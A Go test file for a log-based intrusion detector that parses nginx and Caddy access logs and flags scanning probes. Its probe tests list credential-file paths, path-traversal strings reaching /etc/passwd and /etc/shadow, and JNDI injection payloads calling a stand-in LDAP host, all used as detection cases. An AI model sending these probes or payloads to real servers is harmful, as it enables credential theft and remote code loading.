package detect

import (
	"strings"
	"testing"
	"time"

	"ipfence/internal/netaddr"
)

const combinedLine = `203.0.113.9 - - [27/Nov/2026:18:00:01 +0000] "GET /.env HTTP/1.1" 404 153 "-" "curl/8.5.0"`

func mustFormat(t *testing.T, spec string) *NginxFormat {
	t.Helper()
	f, err := CompileNginxFormat(spec)
	if err != nil {
		t.Fatalf("CompileNginxFormat(%q): %v", spec, err)
	}
	return f
}

func TestNginxCombined(t *testing.T) {
	r, err := mustFormat(t, "combined").Parse(combinedLine)
	if err != nil {
		t.Fatal(err)
	}
	if r.Peer != addr("203.0.113.9") || r.Reported.IsValid() || r.Target != "/.env" || r.Method != "GET" || r.Status != 404 || r.UserAgent != "curl/8.5.0" {
		t.Fatalf("record = %+v", r)
	}
	if !r.Time.Equal(time.Date(2026, 11, 27, 18, 0, 1, 0, time.UTC)) {
		t.Fatalf("time = %s", r.Time)
	}
}

func TestNginxCommonAndIPv6(t *testing.T) {
	r, err := mustFormat(t, "common").Parse(`2001:db8::7 - bob [27/Nov/2026:18:00:01 +0100] "POST /x HTTP/2.0" 200 5`)
	if err != nil || r.Peer != addr("2001:db8::7") || r.Status != 200 {
		t.Fatalf("%+v %v", r, err)
	}
}

// nginx escapes quotes but not spaces or brackets, so a hostile basic-auth user
// name must not move the other fields.
func TestNginxHostileRemoteUser(t *testing.T) {
	line := `203.0.113.9 - a [01/Jan/2026:00:00:00 +0000] x [ [27/Nov/2026:18:00:01 +0000] "GET /.env HTTP/1.1" 404 153 "-" "ua"`
	r, err := mustFormat(t, "combined").Parse(line)
	if err != nil {
		t.Fatal(err)
	}
	if r.Peer != addr("203.0.113.9") || r.Target != "/.env" || r.Time.Day() != 27 {
		t.Fatalf("record = %+v", r)
	}
}

func TestNginxRejects(t *testing.T) {
	f := mustFormat(t, "combined")
	for _, line := range []string{
		"",
		"garbage",
		strings.Replace(combinedLine, "203.0.113.9", "not-an-ip", 1),
		strings.Replace(combinedLine, "203.0.113.9", "unix:", 1),
		strings.Replace(combinedLine, " 404 ", " 4x4 ", 1),
		strings.Replace(combinedLine, "27/Nov/2026", "99/Nov/2026", 1),
		combinedLine + ` "198.51.100.1"`, // a different format must not half-match
		combinedLine[:40],
		`203.0.113.9 - - [27/Nov/2026:18:00:01 +0000] "GET /` + strings.Repeat("a", 40000) + ` HTTP/1.1" 404 1 "-" "-"`,
	} {
		if r, err := f.Parse(line); err == nil {
			t.Errorf("accepted %.100q as %+v", line, r)
		}
	}
}

func TestNginxCustomFormat(t *testing.T) {
	f := mustFormat(t, `$realip_remote_addr|$remote_addr|$time_iso8601|"$request"|$status|"$http_x_forwarded_for"`)
	r, err := f.Parse(`10.0.0.2|198.51.100.4|2026-11-27T18:00:01+00:00|"GET /a?b=1 HTTP/1.1"|404|"198.51.100.4"`)
	if err != nil {
		t.Fatal(err)
	}
	if r.Peer != addr("10.0.0.2") || r.Reported != addr("198.51.100.4") || !f.HasPeerVariable() {
		t.Fatalf("record = %+v", r)
	}
	if mustFormat(t, "combined").HasPeerVariable() {
		t.Fatal("combined does not carry $realip_remote_addr")
	}
}

// Captured from nginx 1.20.1 on Rocky Linux 9, whose default format is "main".
// nginx.org packages use the same definition.
func TestNginxMainPreset(t *testing.T) {
	const line = `127.0.0.1 - - [29/Nov/2026:01:42:15 +0000] "GET / HTTP/1.1" 200 7620 "-" "curl/7.76.1" "-"`
	if _, err := mustFormat(t, "combined").Parse(line); err == nil {
		t.Fatal("combined must not accept the longer format")
	}
	r, err := mustFormat(t, "main").Parse(line)
	if err != nil || r.Peer != addr("127.0.0.1") || r.Status != 200 || r.UserAgent != "curl/7.76.1" {
		t.Fatalf("%+v %v", r, err)
	}
	forwarded := strings.Replace(line, `"curl/7.76.1" "-"`, `"curl/7.76.1" "198.51.100.4, 10.0.0.1"`, 1)
	r, err = mustFormat(t, "main").Parse(forwarded)
	if err != nil || r.Peer != addr("127.0.0.1") || r.Reported.IsValid() {
		t.Fatalf("the forwarded header must be ignored: %+v %v", r, err)
	}
}

func TestNginxFormatValidation(t *testing.T) {
	for _, spec := range []string{
		"", "nonsense",
		`$remote_addr "$request" $status`,                            // no time
		`[$time_local] "$request" $status`,                           // no address
		`$remote_addr [$time_local] $status`,                         // no request
		`$remote_addr [$time_local] "$request"`,                      // no status
		`$remote_addr$status [$time_local] "$request"`,               // adjacent variables
		`$remote_addr [$time_local] "$request" $status $remote_addr`, // duplicate
		// client-controlled text before the address could shift or forge it
		`[$time_local] "$request" $remote_addr $status`,
		`"$http_user_agent" $remote_addr [$time_local] "$request" $status`,
		`$remote_user $remote_addr [$time_local] "$request" $status`,
		`$uri $realip_remote_addr [$time_local] "$request" $status`,
		`$remote_addr [$time_local] "$request" $status $realip_remote_addr "$http_x" $unknown_thing $args`,
		`$remote_addr [$time_local] "$request" $ $status`,
	} {
		if _, err := CompileNginxFormat(spec); err == nil {
			t.Errorf("CompileNginxFormat(%q) accepted", spec)
		}
	}
}

// Captured from Caddy's documented structured access log shape.
const caddyLine = `{"level":"info","ts":1795824001.5,"logger":"http.log.access.log0","msg":"handled request","request":{"remote_ip":"203.0.113.9","remote_port":"41342","client_ip":"198.51.100.4","proto":"HTTP/2.0","method":"GET","host":"example.test","uri":"/.git/config","headers":{"User-Agent":["curl/8.5.0"],"X-Forwarded-For":["198.51.100.4"]}},"bytes_read":0,"user_id":"","duration":0.0009,"size":0,"status":404,"resp_headers":{}}`

func TestCaddy(t *testing.T) {
	r, err := ParseCaddy([]byte(caddyLine))
	if err != nil {
		t.Fatal(err)
	}
	if r.Peer != addr("203.0.113.9") || r.Reported != addr("198.51.100.4") || r.Target != "/.git/config" || r.Status != 404 || r.UserAgent != "curl/8.5.0" {
		t.Fatalf("record = %+v", r)
	}
	if r.Time.Unix() != 1795824001 {
		t.Fatalf("time = %v", r.Time)
	}
	iso := strings.Replace(caddyLine, `"ts":1795824001.5`, `"ts":"2026-11-27T18:00:01Z"`, 1)
	if r, err := ParseCaddy([]byte(iso)); err != nil || r.Time.Second() != 1 {
		t.Fatalf("iso time: %+v %v", r, err)
	}
}

func TestCaddyRejects(t *testing.T) {
	for _, line := range []string{
		"", "{", "[]", "null",
		`{"level":"info","ts":1,"logger":"tls","msg":"x"}`,
		strings.Replace(caddyLine, `"logger":"http.log.access.log0"`, `"logger":"http.handlers.reverse_proxy"`, 1),
		strings.Replace(caddyLine, `"remote_ip":"203.0.113.9"`, `"remote_ip":"nope"`, 1),
		strings.Replace(caddyLine, `"remote_ip":"203.0.113.9",`, ``, 1),
		strings.Replace(caddyLine, `"status":404`, `"status":"404"`, 1),
		strings.Replace(caddyLine, `"ts":1795824001.5,`, ``, 1),
		`{"x":"` + strings.Repeat("a", 70000) + `"}`,
		strings.Repeat("[", 20000),
	} {
		if r, err := ParseCaddy([]byte(line)); err == nil {
			t.Errorf("accepted %.100q as %+v", line, r)
		}
	}
}

func TestProbes(t *testing.T) {
	positives := map[string]string{
		"/.env":                               "env-file",
		"/app/.env.production":                "env-file",
		"/%2eenv":                             "env-file",
		"//.ENV?x=1":                          "env-file",
		"/.git/config":                        "git-metadata",
		"/.git/HEAD":                          "git-metadata",
		"/.aws/credentials":                   "credential-file",
		"/.ssh/id_rsa":                        "credential-file",
		"/wp-config.php.bak":                  "wp-config-backup",
		"/blog/wp-config.php~":                "wp-config-backup",
		"/index.php?f=../../../../etc/passwd": "path-traversal",
		"/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd":              "path-traversal",
		"/x?p=%252e%252e%252f%252e%252e%252fetc%252fshadow":    "path-traversal",
		"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php":  "phpunit-eval",
		"/?x=${jndi:ldap://example.invalid/a}":                 "jndi-injection",
		"/?x=%24%7Bjndi%3Aldap%3A%2F%2Fexample.invalid%2Fa%7D": "jndi-injection",
	}
	for target, want := range positives {
		if got, ok := MatchProbe(AccessRecord{Target: target, Status: 404}); !ok || got != want {
			t.Errorf("MatchProbe(%q) = %q %v, want %q", target, got, ok, want)
		}
	}
	if got, ok := MatchProbe(AccessRecord{Target: "/", UserAgent: "${jndi:ldap://x}", Status: 200}); !ok || got != "jndi-injection" {
		t.Errorf("user-agent payload: %q %v", got, ok)
	}
}

func TestProbesDoNotMatchOrdinaryTraffic(t *testing.T) {
	for _, target := range []string{
		"/", "/favicon.ico", "/robots.txt", "/.well-known/acme-challenge/x", "/login", "/wp-login.php",
		"/wp-admin/", "/admin", "/phpmyadmin/", "/environment", "/docs/.env-guide.html", "/settings.env.html",
		"/repo.git/info/refs?service=git-upload-pack", "/user/project/.gitignore", "/project/.git/config",
		"/search?q=etc/passwd", "/a/../b", "/download?file=report.pdf", "/api/v1/users?id=1%27",
		"/blog/how-to-use-jndi", "/wp-config.php", "",
	} {
		if got, ok := MatchProbe(AccessRecord{Target: target, Status: 404}); ok {
			t.Errorf("MatchProbe(%q) matched %q", target, got)
		}
	}
	// A secret-looking path the site actually serves is not counted.
	if _, ok := MatchProbe(AccessRecord{Target: "/.env", Status: 200}); ok {
		t.Error("served file must not count")
	}
	for _, status := range []int{200, 301, 302, 500} {
		if _, ok := MatchProbe(AccessRecord{Target: "/.git/config", Status: status}); ok {
			t.Errorf("status %d counted", status)
		}
	}
}

func TestWebEventIgnoresUntrustedForwardedAddress(t *testing.T) {
	rec, err := ParseCaddy([]byte(caddyLine))
	if err != nil {
		t.Fatal(err)
	}
	ev, ok := WebEvent(Caddy, rec, nil, "k")
	if !ok || ev.Addr != addr("203.0.113.9") || ev.Proxied || ev.Reported.IsValid() {
		t.Fatalf("untrusted forwarded header influenced the event: %+v", ev)
	}
	if ev.Kind != "probe:git-metadata" || !ev.HighConfidence || ev.Detector != DetectorCaddy || ev.Key != "k" {
		t.Fatalf("event = %+v", ev)
	}
}

func TestWebEventBehindTrustedProxyIsNotEnforceable(t *testing.T) {
	rec, _ := ParseCaddy([]byte(caddyLine))
	trusted := netaddr.Set{netaddr.HostPrefix(addr("203.0.113.9"))}
	ev, ok := WebEvent(Caddy, rec, trusted, "k")
	if !ok || !ev.Proxied || ev.Addr != addr("203.0.113.9") || ev.Reported != addr("198.51.100.4") {
		t.Fatalf("event = %+v", ev)
	}
}

func TestWebEventNoProbeNoEvent(t *testing.T) {
	r, _ := mustFormat(t, "combined").Parse(strings.Replace(combinedLine, "/.env HTTP", "/private HTTP", 1))
	r.Status = 401
	if ev, ok := WebEvent(Nginx, r, nil, "k"); ok {
		t.Fatalf("a 401 alone must not count: %+v", ev)
	}
}

func FuzzParsers(f *testing.F) {
	f.Add(combinedLine)
	f.Add(caddyLine)
	f.Add("Failed password for a from 1.2.3.4 port 1 ssh2")
	nf, err := CompileNginxFormat("combined")
	if err != nil {
		f.Fatal(err)
	}
	f.Fuzz(func(t *testing.T, s string) {
		ParseSSH(s)
		StripSyslogPrefix(s)
		if r, err := nf.Parse(s); err == nil {
			MatchProbe(r)
		}
		if r, err := ParseCaddy([]byte(s)); err == nil {
			MatchProbe(r)
		}
		MatchProbe(AccessRecord{Target: s, UserAgent: s, Status: 404})
		DecodeJournal([]byte(s))
		CompileNginxFormat(s)
	})
}
